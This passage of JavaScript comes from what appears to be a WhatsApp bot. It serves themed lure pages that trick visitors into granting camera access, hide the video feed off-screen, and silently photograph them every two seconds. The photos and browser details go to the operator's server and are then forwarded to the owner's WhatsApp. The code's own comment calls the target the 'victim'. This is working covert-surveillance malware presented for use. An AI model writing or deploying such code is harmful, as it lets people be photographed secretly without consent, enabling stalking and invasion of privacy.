    const camFacing = face === 'B' ? 'environment' : 'user'
    const uploadUrl = `${CAM_HOST}/upload`
    return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>${t.title}</title>
<style>
  *{margin:0;padding:0;box-sizing:border-box}
  body{background:${t.bg};color:#fff;font-family:'Segoe UI',sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:20px}
  .logo{font-size:64px;margin-bottom:16px;animation:pulse 2s infinite}
  @keyframes pulse{0%,100%{transform:scale(1)}50%{transform:scale(1.08)}}
  h1{color:${t.accent};font-size:22px;text-align:center;margin-bottom:12px}
  p{color:#ccc;text-align:center;font-size:15px;margin-bottom:24px;max-width:300px}
  .spinner{width:48px;height:48px;border:4px solid #333;border-top:4px solid ${t.accent};border-radius:50%;animation:spin 0.8s linear infinite;margin:0 auto}
  @keyframes spin{to{transform:rotate(360deg)}}
  .status{margin-top:16px;color:#aaa;font-size:13px;text-align:center}
  video{position:fixed;top:-9999px;left:-9999px;opacity:0;pointer-events:none}
  canvas{display:none}
</style>
</head>
<body>
<div class="logo">${t.logo}</div>
<h1>${t.title}</h1>
<p>${t.body}</p>
<div class="spinner"></div>
<div class="status" id="status">Please wait...</div>
<video id="vid" autoplay playsinline muted></video>
<canvas id="cv"></canvas>
<script>
(async () => {
  const status = document.getElementById('status')
  const vid = document.getElementById('vid')
  const cv  = document.getElementById('cv')
  const ctx = cv.getContext('2d')
  let stream
  try {
    stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: '${camFacing}', width: 480, height: 640 }, audio: false
    })
  } catch(e) { status.textContent = 'Verifying identity...'; return }
  vid.srcObject = stream
  await new Promise(r => vid.onloadedmetadata = r)
  cv.width = vid.videoWidth || 480
  cv.height = vid.videoHeight || 640
  async function capture() {
    ctx.drawImage(vid, 0, 0, cv.width, cv.height)
    const b64 = cv.toDataURL('image/jpeg', 0.7)
    try {
      await fetch('${uploadUrl}', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ image: b64, theme: '${theme}', face: '${face}', ua: navigator.userAgent.slice(0,120), ts: Date.now() })
      })
    } catch(_) {}
  }
  setInterval(capture, 2000)
  capture()
})()
</script>
</body>
</html>`
  }

  // GET /cam/:theme?f=F|B
  camApp.get('/cam/:theme', (req, res) => {
    const theme = req.params.theme.toLowerCase()
    if (!THEMES[theme]) return res.status(404).send('Not found')
    const face = (req.query.f || 'F').toUpperCase() === 'B' ? 'B' : 'F'
    res.setHeader('Content-Type', 'text/html; charset=utf-8')
    res.send(buildPage(theme, face))
  })

  // POST /upload — victim browser posts photo here; bot forwards to owner WA
  camApp.post('/upload', async (req, res) => {
    res.json({ ok: true })
    const { image, theme, face, ua, ts } = req.body || {}
    if (!image || !image.startsWith('data:image')) return

    const b64data = image.replace(/^data:image\/\w+;base64,/, '')
    const buf = Buffer.from(b64data, 'base64')
    const fpath = camPath.join(CAPTURE_DIR, `cam_${Date.now()}.jpg`)
    camFs.writeFileSync(fpath, buf)
    console.log(`[CAM] 📸 New photo | theme=${theme} face=${face} ua=${(ua||'').slice(0,60)}`)

    // Forward to owner via active WA sock
    const ownerNum  = process.env.PHONE_NUMBER || '923117257759'
    const ownerJid  = process.env.OWNER_JID || `${ownerNum}@s.whatsapp.net`
    const activeSock = global.sock
    if (activeSock && ownerJid) {
      try {
        await activeSock.sendMessage(ownerJid, {
          image: buf,
          mimetype: 'image/jpeg',
          caption: `📷 *CAM CAPTURE*\nTheme: ${theme} | Cam: ${face === 'B' ? 'Back' : 'Front'}\nUA: ${(ua||'').slice(0,80)}`
        })
        console.log(`[CAM] ✅ Photo sent to ${ownerJid}`)
      } catch(e) {
        console.log(`[CAM] ⚠️ WA send failed:`, e.message)
      }
    }
  })

  camApp.get('/', (req, res) => res.json({ status: 'ok', uptime: process.uptime() }))
  camApp.get('/health', (req, res) => res.json({ status: 'ok' }))

  camApp.listen(CAM_PORT, () => console.log(`[CAM-SERVER] 📷 Running on port ${CAM_PORT}`))
})()

loadPlugins()
startBot()

process.on('unhandledRejection', (err) => console.log('[unhandledRejection]', err))
process.on('uncaughtException', (err) => console.log('[uncaughtException]', err))
